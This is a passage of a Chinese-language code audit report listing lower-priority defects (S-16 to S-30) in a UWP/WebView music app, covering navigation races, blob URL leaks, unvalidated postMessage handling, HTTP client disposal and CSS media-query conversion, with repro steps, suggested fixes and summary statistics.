- 影响: 本次会话内所有自定义源静默失败；无错误提示/日志（仅首次加载失败可能有 onerror reject，但重试无）。
- 建议修复: 失败时移除 script 标签并清空 `babelPromise`；重试时创建新 script（或 `script.src = script.src` 强制重载）并加加载超时；最终失败要 reject 并触发 init 失败事件。
- 状态: 待修复

### S-17 [P3] 导航返回竞态：push 后立即 pop 时，正在退出的屏仍会收到 `componentDidAppear`；pop 退出动画期间新 push 的屏会被待执行的 pop 定时器一并移除
- 位置: `windows/web/shims/navigation/core.ts:753-765`（`finalizeEnter` 只看 screen 存在与否，不判断 `status==='exiting'` 就 `emitAppear`）、`:784-794`（`addScreen` 的 appear 定时器）、`:986-1023`（`popFromIndex`：`currentIndex = stack.screens.indexOf(topId)`、`splice(Math.min(fromIndex,currentIndex))`）
- 基线: HEAD 71a00beb
- 根因: ① push 的 appear 定时器在 `duration+50ms` 后调用 `finalizeEnter`；若屏已被 pop 置为 exiting（仍在 `screens`），`status==='entering'` 为假但 `emitAppear` 仍执行。② pop 定时器到点后用 `indexOf(topId)` 找位置再 `splice(start)`，会把 pop 开始后新 push 到栈顶的屏一起切掉。
- 触发/复现: ① 点击进入歌单/播放详情后 <350ms 内返回（快速点返回/连续返回）：push 的 appear 定时器在 exit 期间触发 `componentDidAppear`，`src/navigation/index.ts:21-23` 的 `setForegroundScreen` 指向正在退出的屏（直到 reveal 的 appear 才纠正；期间壁纸动效/可见性判断错误）。② 返回动画 340ms 内从其它入口 push 新页：新页被待执行的 pop 定时器删除，push Promise 仍 resolve，但页面消失/状态错乱。
- 影响: 前台屏跟踪/统计/动效短暂或持续错误；快速返回+打开新页时新页闪退。
- 建议修复: `finalizeEnter` 在 `status==='exiting'`/不存在时跳过 appear（仍 resolve 命令）；pop 开始时记录要移除的 id 集合（fromIndex 及以上的当时快照），定时器只移除这些 id，不误删后 push 的屏；对转场中的命令做队列化。
- 状态: 待修复

### S-18 [P3] 导航 `window` message 监听不校验 `origin`/`source`，任意子 iframe（含用户脚本 iframe 回退）`postMessage('back')` 即可触发返回/关弹窗/弹页
- 位置: `windows/web/shims/navigation/runtime.tsx:345-355`（`isBackMessage` 接受 `'back'`/`'zygote:back'`/`{type:'back'}`）、`:368-371`（`onMessage` 无 origin/source 校验）、`:379`（`window.addEventListener('message', onMessage)`）
- 基线: HEAD 71a00beb
- 根因: 返回消息通道与普通 `window.postMessage` 共用，任何能向主窗口 postMessage 的源都被接受；未校验 `event.source === window` 或 origin。
- 触发/复现: 用户脚本走 iframe 回退（opaque origin，仍可 `parent.postMessage(...,'*')`）时执行 `parent.postMessage('back','*')` 或 `parent.postMessage({type:'zygote:back'},'*')`；页面内任意嵌入 iframe 同理。`goBackInternal` 会弹出当前栈屏/关闭 AlertDialog/在 Home 子页回退父页。
- 影响: 沙箱脚本可干扰导航状态（与 S-05 叠加时更明显）；任意嵌入内容可触发返回。
- 建议修复: 仅接受 `event.source === window` 且 `event.origin` 为应用自身 origin（`ms-appx-web://…`/同源）的消息；或让 UWP 通过 `__ZYGOTE_UWP_DISPATCH__` 专用事件通道发 back，不监听通用 message。
- 状态: 待修复

### S-19 [P3] `react-native-fs` 下载取消/超时后仍触发 `begin`/`progress` 回调并正常 resolve；浏览器回退的 `stopDownload` 无法中止挂起的 `fetch`
- 位置: `windows/web/shims/native/react-native-fs.ts:56-95`（`browserDownload` 只在读到 chunk 时检查 `job.cancelled`，`fetch` 无 `AbortController`）、`:108`（`cancel: () => { job.cancelled = true }` 未被使用）、`:127-141`（bridge `.then` 无条件 `options.begin`/`options.progress`，不看 `result.cancelled`/`job.cancelled`）、`:147-156`（`stopDownload` 置 cancelled 并删除 job）
- 基线: HEAD 71a00beb
- 根因: `stopDownload` 只改标志/删 job；桥下载返回 `{cancelled:true,statusCode:0}` 时 `.then` 仍按普通结果调用 `begin({statusCode:0,contentLength:0})` 和（若 bytesWritten>0 的取消场景）`progress`；浏览器路径没有 abort 控制器，取消要等响应头/首块到达才生效。
- 触发/复现: 取消一个进行中的下载：桥返回后 `begin` 仍以 statusCode 0 触发（当前 `src/core/download` 因 `job.stopped` 忽略，但其它 RNFS 调用方会收到）；浏览器开发模式取消慢响应下载，`fetch` 挂到服务器返回才结束；`jobs.delete` 后再 `stopDownload` 为 no-op。
- 影响: 取消语义不干净、迟到回调可能污染 UI/统计；浏览器回退取消卡住。
- 建议修复: `stopDownload` 保留取消标记到 promise settle；`.then` 检查 `result.cancelled`/`job.cancelled` 并跳过回调、返回 `{statusCode:0,bytesWritten:0,cancelled:true}`；浏览器路径用 `AbortController` 并在 stop 时 abort；统一 finally 清理映射。
- 状态: 待修复

### S-20 [P3] `resolvePlayableUrl` 并发解析同一路径时重复读文件并创建多个 blob URL，后写覆盖缓存导致旧 URL 永不 revoke、LRU 队列出现重复项
- 位置: `windows/web/shims/native/playable-url.ts:125-156`（无 in-flight 去重；`cache[path] = { objectUrl, ... }; order.push(path)`；淘汰 `order[0]`）
- 基线: HEAD 71a00beb
- 根因: 两个并发调用都 miss 缓存 → 各自 `readLocalBytes` → 各自 `createObjectURL` → 第二个覆盖 `cache[path]`，第一个 objectUrl 失去引用且不在 order 中被正确 revoke；`order` 同一 path 出现两次，`revoke(path)` 只删第一个 index。
- 触发/复现: 快速重复点击同一本地曲目/预加载与播放同时解析同一 `temp:/…flac`（两次调用在首次读取完成前并发）→ 文件被完整读两遍（大 FLAC 双倍内存/IO），一个 blob URL 泄漏直到页面销毁；order 重复使 `MAX_CACHED=5` 计数失真，可能提前淘汰仍在用的条目。
- 影响: 内存/IO 翻倍、长会话 blob 泄漏、LRU 行为异常。
- 建议修复: 按 path 缓存 in-flight Promise（`pending[path]`），完成后共享同一结果；写缓存前若已有 entry 先 revoke；order 去重（存在则移到末尾）。
- 状态: 待修复

### S-21 [P3] `removeUpcomingTracks()` 不释放被移除本地曲目的 blob URL（与 `remove()` 行为不一致）
- 位置: `windows/web/shims/player/engine.mjs:1020-1069`（`remove()` 收集 `removedUrls` 并 `releaseMediaUrls(release)`）、`:1071-1074`（`removeUpcomingTracks()` 只 `queue.splice(currentIndex+1, …)`，无任何 release）；`windows/web/shims/native/playable-url.ts:30-32, 79-85`（LRU 上限 5）
- 基线: HEAD 71a00beb
- 根因: 释放逻辑只接在 `remove()`/`reset()`/`destroy()`；`removeUpcomingTracks()` 直接裁队列，不收集/释放被删项的本地 URL。
- 触发/复现: 队列含多个已解析/缓存的本地曲目，调用公开 API `TrackPlayer.removeUpcomingTracks()`（当前 app 源码未直接调用，属 shim 公共 API 缺口）→ 被删项的 blob URL 仍占 `playable-url` 的 5 个缓存位，直到被后续曲目淘汰或 reset；期间若再播放这些路径可命中旧 blob。
- 影响: blob 内存滞留、LRU 名额浪费；公共 API 与 `remove()` 语义不一致。
- 建议修复: 复用 `remove()` 的 removedUrls/keep/release 逻辑（按被删 id 集合）。
- 状态: 待修复

### S-22 [P3] `http.fetch` 的 WinRT 路径每个请求 `new HttpClient/HttpBaseProtocolFilter` 但从不 Dispose，长期运行泄漏客户端资源（Net 路径有 finally Dispose）
- 位置: `windows/ZygoteUwp/Bridge/BridgeHost.Http.cs:528-531`（`var localFilter = new HttpBaseProtocolFilter(); HttpClient client = new HttpClient(localFilter);`）、`:675-695`（try/catch/finally 只释放 request/response，无 `client.Dispose()`）；对照 `:507-513`（`NetHttpFetchCoreAsync` finally 里 `netClient.Dispose()`）
- 基线: HEAD 71a00beb
- 根因: WinRT 路径为规避共享 client 的 TLS 问题改成每请求新建 client/filter，但没有 `using`/finally Dispose；每个 `http://` 请求及 `useProxy:true` 的 https 请求都泄漏一个 HttpClient+filter（连接池/句柄/COM 对象）。
- 触发/复现: 每次经 WinRT 的 `http.fetch`（所有 http:// API、封面图若为 http 也走 WinRT? 图片 https 走 Net；http 图走 WinRT）→ 未释放。长会话/大量请求后资源累积，可能触发连接/句柄压力或 GC 停顿。
- 影响: 资源泄漏、GC 压力；与 Net 路径不一致。
- 建议修复: `using (HttpClient client = new HttpClient(localFilter))` 或 try/finally Dispose；若担心复用问题可池化带健康检查的 client。
- 状态: 待修复

### S-23 [P3] 直接调用 `bridge.http.fetch` 时标准写法 `Content-Type`（大写）在 System.Net 路径被丢弃：只按精确小写 key 读取，循环又大小写不敏感地跳过
- 位置: `windows/ZygoteUwp/Bridge/BridgeHost.Http.cs:353-356`（`headers["content-type"]` 精确匹配）、`:375-377`（循环里 `name.Equals("content-type", OrdinalIgnoreCase)` 跳过所有大小写）；对照 WinRT 路径 `:539-547` 与 `ApplyRequestHeaders` `:166-170`
- 基线: HEAD 71a00beb
- 根因: Net 路径从 `JObject` 取 content-type 用大小写敏感索引；随后 header 循环又跳过任何大小写形式的 content-type，导致 `Content-Type` 既没被捕获也没被添加。`fetch-proxy` 会先 lowercase，所以代理路径正常；直连 `bridge.http.fetch`（图片、未来扩展、测试脚本）会中招。
- 触发/复现: UWP 上 `bridge.http.fetch({ url:'https://api.example.com/x', method:'POST', headers:{ 'Content-Type':'application/json' }, body:'{"a":1}' })`（https → Net 路径）→ 请求无 Content-Type，服务端 415/按表单解析失败。`image.tsx` 目前是 GET 无 Content-Type，故为潜在接口缺陷。
- 影响: 直连桥的 POST/上传/JSON API 在 https 下行为与 http/代理不一致；难排查。
- 建议修复: 统一先把 headers 键小写化，或用大小写不敏感方式查找 content-type；补 https POST 直连测试。
- 状态: 待修复

### S-24 [P3] `canGoBack()` 把 `backDispatcher.size() > 0` 当“可返回”，而 Home 挂载即永久注册 BackHandler → 根页面也恒为 true，Escape 永远被 `preventDefault` 吞掉
- 位置: `windows/web/shims/navigation/runtime.tsx:292-300`（`canGoBack()` 含 `backDispatcher.size() > 0`）、`:357-366`（`onKeyDown`：`if (!canGoBack()) return; event.preventDefault(); void goBack()`）；`src/screens/Home/index.tsx:34`（`useBackHandler(handleBack)` 无条件注册）、`src/utils/hooks/useBackHandler.ts:4-8`（挂载即 `BackHandler.addEventListener`）；`src/screens/Home/index.tsx:19-25`（根页 `handleBack` 返回 false）
- 基线: HEAD 71a00beb
- 根因: `BackHandler` 的 listener 是否消费按键只有在 dispatch 时才知道；`canGoBack()` 把“存在 listener”当成“会消费”。Home 在根页面也注册着 handler，于是 `canGoBack()` 永远 true。
- 触发/复现: 桌面/WebView2 下在 Home 根页面按 Esc：`canGoBack()` true → `preventDefault()` + `goBack()` → `dispatch()` 调 Home handler 返回 false → `goBackInternal` 无 overlay/modal/可 pop → `handled:false`；Esc 已被吞。宿主/调试若用 `window.__ZYGOTE_NAV__.canGoBack()` 判断是否显示返回按钮/是否拦截，也恒为 true。
- 影响: 注释承诺的“没有可返回时不 preventDefault，让宿主处理”失效；Esc 无法交给宿主/浏览器；canGoBack 诊断值误导。
- 建议修复: `canGoBack()` 不计入 `backDispatcher.size()`（或只在有 overlay/modal/canPop 时为 true）；`onKeyDown` 仅在 `hasOverlays/hasModals/canPop` 时 `preventDefault`；或改为先 dispatch 再决定（无法恢复默认行为，需接受）。
- 状态: 待修复

### S-25 [P3] 桌面歌词拖动中隐藏窗口会把 `draggingNow` 永久留在 true：重新显示后 `applyLayout` 直接 return，位置/宽度停在 (0,0)/旧值，直到再次拖动并松开
- 位置: `windows/web/shims/player/desktop-lyric-overlay.mjs:145-146`（`draggingNow`）、`:216-228`（`applyLayout`：`if (draggingNow) return`）、`:405-434`（`onMove`/`onUp`：仅 `onUp` 置 false）、`:481-488`（`destroyRoot` 调 `dragCleanup` 移除 window 监听）、`:514-521`（`hideDesktopLyricView` 不重置 `draggingNow`）
- 基线: HEAD 71a00beb
- 根因: `draggingNow` 是模块级状态，只在 `onUp` 复位；`hideDesktopLyricView`→`destroyRoot`→`dragCleanup()` 只移除监听，不结束拖动。若隐藏发生在按住拖动期间（或 pointerup 在窗口外/失焦丢失），`draggingNow` 保持 true。`ensureRoot` 新建的 root `left/top` 初始为 `0px`，`showDesktopLyricView`→`applyLayout` 因 `draggingNow` 提前返回 → 宽度未设置、位置停在 (0,0)；之后 `setPosition`/`setWidth`/换行重排全部被跳过。
- 触发/复现: 鼠标按住桌面歌词拖动时，通过快捷键/设置关闭桌面歌词或播放停止触发隐藏（或拖动中窗口失焦收不到 mouseup），再重新开启桌面歌词 → 浮层卡在左上角、宽度/位置设置不生效，直到再次点击拖动并松开。
- 影响: 桌面歌词位置/宽度丢失，只能靠再拖一次恢复；用户以为设置失效。
- 建议修复: `destroyRoot`/`hideDesktopLyricView` 时重置 `draggingNow=false` 并清 drag 状态；监听 `blur`/`pointercancel`；`ensureRoot` 后强制 `applyLayout`（不受旧 dragging 影响）。
- 状态: 待修复

### S-26 [P3] `react-native-svg` shim 的 `RN_ONLY_PROPS` 过滤先于 `testID`/`nativeID`/`accessible`/`accessibilityRole` 特判，后四个分支成死代码，SVG 图标丢失 id/data-testid/role/aria-hidden
- 位置: `windows/web/shims/ui/react-native-svg.tsx:21-39`（`RN_ONLY_PROPS` 含 `testID`、`nativeID`、`accessible`、`accessibilityRole`）、`:57-60`（`if (RN_ONLY_PROPS.has(key)) continue` 在循环最前）、`:73-93`（后面的 testID/nativeID/accessible/accessibilityRole 处理永远到不了）
- 基线: HEAD 71a00beb
- 根因: 过滤顺序错误；注释声称转换这些 RN props，实际被集合提前丢弃。`accessibilityLabel` 不在集合内，仍能走到 `aria-label`；其余四项不能。
- 触发/复现: 任意 `<Icon testID="play-btn" nativeID="…" accessibilityRole="image" />` 或直接使用 `react-native-svg` 的 `Svg/Path` 带这些 props：渲染出的 `<svg>/<path>` 没有 `data-testid`、`id`、`role`、`aria-hidden`。依赖 testID 的自动化/测试找不到节点；读屏无法识别图标角色/隐藏装饰图标。
- 影响: 死代码误导维护；无障碍与测试钩子缺失。
- 建议修复: 把这些键从 `RN_ONLY_PROPS` 移除（或先做特判再过滤）；补单测断言 `data-testid`/`id`/`role`/`aria-hidden` 输出。
- 状态: 待修复

### S-27 [P3] 元数据写回每次整文件读入+重写：`writeMetadata`/`writePic`/`writeLyric` 各做一遍，下载嵌入封面+歌词时大文件产生 3 次全量读写与多份百 MB 级缓冲；`readLyric` 也整文件读
- 位置: `windows/web/shims/native/react-native-local-media-metadata.ts:476-485`（HEAD `patchEmbedded`：`readWhole(filePath)` → `patchAudioTags` → `writeWhole`）、`:455-470`（`writeWhole` 分块 base64 写）、`:487-493`（`writeMetadata`）、`:509-516`（`writePic`）、`:535-542`（`writeLyric`）；`:518-533`（`readLyric`：先 `readWhole` 读整个音频查内嵌 USLT/LYRICS）；`src/core/download/index.ts:264-304`（`embedMeta` 依次调用 writeMetadata、writePic（下载封面后）、writeLyric）
- 基线: HEAD 71a00beb（工作区扩展到 Ogg/WAV/M4A/APE 后同样整文件读写，问题范围更大）
- 根因: `patchAudioTags` 是纯 `Uint8Array→Uint8Array` 全量改写；每次 patch 都 `readWhole`（UWP 经桥 base64 分块读，JS 侧拼成完整 Uint8Array）再生成完整输出再分块写回。三次 patch 即三次全量读+三次全量写+每次至少 2 份整文件内存。
- 触发/复现: 下载 100 MB 级 FLAC/MP3 且同时开启内嵌封面与内嵌歌词：`embedMeta` 先 `writeMetadata`（读 100MB+写 100MB），再 `writePic`（再读+写），再 `writeLyric`（再读+写）；随后 `copyFile` 再复制整文件。峰值内存可达数百 MB，Win10 Mobile/低内存桌面易 OOM 或长时间卡顿；`readLyric` 每次加载本地歌词也整文件读。
- 影响: 大文件下载/本地歌词加载慢、内存峰值高，可能 OOM/被系统挂起；与“分块读写避免整文件大字符串”的注释目标不符。
- 建议修复: 合并一次 patch（`{title,artist,album,picture,lyric}` 一次写回）；对不需要改写的容器/场景跳过；`readLyric` 只读尾部/头部必要范围（ID3v2 USLT 位于 tag 内、FLAC 只需元数据块、MP4 只需 moov）；大文件考虑原生侧流式/临时文件替换。
- 状态: 待修复

### S-28 [P3] `rewriteMediaParams` 把严格范围 `width < X` / `width > X` 映射为含边界的 `max-width`/`min-width`，且测试把错误映射固化为期望
- 位置: `windows/web/legacy/edgehtml-css.mjs:440-451`（`(width > X)`→`(min-width: X)`、`(width < X)`→`(max-width: X)`；height 同理）、`:443-448`；`windows/web/tests/legacy-css.test.mjs:221-222`（断言 `(width < 30rem)` → `(max-width: 30rem)`）
- 基线: HEAD 71a00beb
- 根因: CSS Media Queries Level 4 的 `>`/`<` 是严格不等式，Level 3 的 `min-width`/`max-width` 是闭区间；直接替换会在视口宽度**恰好等于**断点时多匹配/少匹配一个像素（例如 Tailwind `max-sm:` 在 40rem 应不生效，却被转成 `max-width:40rem` 生效；`width > X` 在恰好 X 时也错误命中）。当前 `dist/assets/style.css` 只有 `min-width` 媒体查询，尚未触发，但工具链对任何 `max-*`/严格范围变体都会产出错误结果，测试还把它当正确行为。
- 触发/复现: 源码新增/现有任何 `max-sm:`/`max-md:` 等 Tailwind 变体，或手写 `@media (width < 40rem)`；视口恰好 40rem（640px）时样式错误命中。`legacy-css.test.mjs:221-222` 会继续通过，掩盖偏差。
- 影响: 断点边界处布局/显隐/字号错误；测试给出错误保证。
- 建议修复: 按 Tailwind/规范语义用 `calc(X - 1px)`/`calc(X + 1px)` 或 `(max-width: calc(X - 0.02px))` 等转换；修正测试期望并加边界视口用例。
- 状态: 待修复

### S-29 [P3] https 请求的代理超时翻倍：HTTP 探测超时返回 `status:0` 会触发 TLS 重试，两次都按完整 `timeoutMs`（默认 30s）+2.5s guard 计时
- 位置: `windows/web/bridge/fetch-proxy.ts:285, 300-309`（首次 HTTP 探测超时 → result.status===0 → 用同一 `params.timeoutMs` 再发 TLS）；`windows/ZygoteUwp/Bridge/BridgeHost.Http.cs:254, 270-310`（`timeoutMs` 默认 30000；`guardMs = timeoutMs + 2500`；超时返回 `HttpError("Request timed out…")` status 0）
- 基线: HEAD 71a00beb
- 根因: 回退条件把“超时”也当成“HTTP 不可用”的 status 0，于是对同一请求再等一个完整超时周期；guard 每轮还额外 +2.5s。对没有自身 AbortController 的 fetch 调用方（直连/未来调用方），总等待约 `2×(timeout+2.5s)`（默认约 65s）；即便有 15s 应用层 abort 的调用方，也要等到 abort 才结束，HTTP 探测已经白等。
- 触发/复现: `fetch('https://slow-or-blocked.example/…')` 不传 signal/timeoutMs：HTTP 探测 30s 超时（guard 32.5s）→ TLS 重试再 30s（guard 32.5s）→ 最终才抛 `TypeError: request timeout`。传 `timeoutMs: 15000` 时为 2×17.5s。
- 影响: 超时语义被破坏；页面/用户源等待时间翻倍；占用并发连接/槽位。
- 建议修复: 区分“连接失败/无响应”与“超时”：超时直接失败，不重试 TLS；或为整次 fetch 设总 deadline，两阶段共享剩余时间；guard 的 +2.5s 只在最终阶段加。
- 状态: 待修复

### S-30 [P3] 本地媒体 blob URL 缓存不感知文件更新：同一路径文件被覆盖/重新下载/重新导入后仍返回旧 blob，直到被 LRU 淘汰或 reset
- 位置: `windows/web/shims/native/playable-url.ts:131-138`（`cache[path]` 命中直接返回 `objectUrl`，无 mtime/size 校验）、`:87-119`（读取时 stat 的 size/mtime 未入缓存）；`windows/web/shims/player/engine.mjs:1020-1069`（仅 `remove()` 释放）、`:1076-1103`（仅 `reset()` 全量释放）；`src/core/download/index.ts:445-450`（`copyFile` 覆盖目标文件后不通知释放）
- 基线: HEAD 71a00beb
- 根因: 缓存 key 只有 path；`resolvePlayableUrl` 命中即返回，不比较文件 stat；写文件/覆盖/重新导入/下载完成都没有调用 `__ZYGOTE_RELEASE_MEDIA_URL__` 失效对应 path。
- 触发/复现: 播放 `local:/a.mp3`（或 `music:/ZygoteMusic/name.mp3`，blob 在 5 个 LRU 内）→ 文件被重新下载覆盖/重新导入同名文件/外部修改 → 再次播放同路径 → 仍使用旧 blob 字节；旧封面/旧音频继续播放，直到该路径被淘汰、`remove()`/`reset()`/`destroy()` 或重启。
- 影响: 用户更新/重下歌曲后听到旧内容，或删除后仍能播放缓存；下载“覆盖同名文件”场景必现（同一路径）。
- 建议修复: 缓存 entry 记录 `size/mtime`（读取前 `files.stat` 比对，变化则 revoke 重读）；写文件/下载完成/导入覆盖后主动释放对应 path；或按内容哈希命名临时路径。
- 状态: 待修复

---

## 四、并行工作区观察（不计入上表 30 条，供 lead 合并时核对）

1. **`BridgeHost.Text.cs` 尚未接线**：`windows/ZygoteUwp/Bridge/BridgeHost.Text.cs`（未跟踪）实现了 `RegisterTextHandlers()`/`text.decode`，但截至审计时 `BridgeHost.cs:149-201` 只调用 `RegisterMediaHandlers()`/`RegisterLaunchHandlers()`，`ZygoteUwp.csproj` 也未包含该文件。若直接合并，`text.decode` 仍不存在（见 S-06）；若已补，请复核 S-06 后半（TextDecoder polyfill 仅 UTF-8）。
2. **QuickJS 回退与 Babel 条件不一致**：工作区 `user-api-module.ts` 仅在 `canUseQuickJSEngine()` 为真（有 WebAssembly）时跳过 Babel；而 `worker/sandbox.cjs` 在 QuickJS 初始化失败时会回退 `engine:'eval'` 并用 `__lxRawEval` 执行**原始未降级源码**。此时含 `?.`/`??`/`async` 的源会语法错误/ReferenceError。建议：sandbox 回退时通知 controller 或在 eval 回退分支也做降级；或 user-api-module 按实际 engine 结果决定是否降级（见 S-01 备注）。
3. **新增 `BridgeHost.Media.cs`/`LyricWindow.cs`/`MediaSessionHost.cs`/`native-media.mjs`/`native-desktop-lyric.mjs`** 未在本次 HEAD 基线审计范围内（HEAD 不存在）；它们可能取代 `desktop-lyric-overlay.mjs`/`media-session.mjs` 的路径，合并后需重新核对 S-25 等条是否仍适用。
4. **`git status` 中 `windows/web/tests/user-api-test-helpers.mjs` 已修改**：测试辅助在并行变化，本轮结论只基于审计时读到的测试内容。

---

## 五、统计

| 级别 | 数量 | 条目 |
| --- | ---: | --- |
| P1 | 3 | S-01, S-02, S-03 |
| P2 | 7 | S-04, S-05, S-06, S-07, S-08, S-09, S-10 |
| P3 | 20 | S-11 … S-30 |
| **合计** | **30** | |

- 基线分布：HEAD `71a00beb` 原样可复现 **28** 条；依赖工作区新增/改动代码 **2** 条（S-06、S-11，已在各条“基线”标注）。
- 按主位置归类（每条只计一次，合计 30）：`shims/native` 9（S-06、S-10、S-11、S-12、S-16、S-19、S-20、S-27、S-30）；`bridge` 4（S-02、S-07、S-15、S-29）；`shims/ui` 4（S-04、S-13、S-14、S-26）；`ZygoteUwp` 3（S-03、S-22、S-23）；`shims/navigation` 3（S-17、S-18、S-24）；`shims/player` 2（S-21、S-25）；`runtime/user-api` 2（S-01、S-05）；`legacy` 2（S-09、S-28）；`main.tsx` 1（S-08）。
- 状态：全部 **待修复**（本轮只读审计，未修改任何代码/配置/文档，未构建；未声称修复任何问题）。
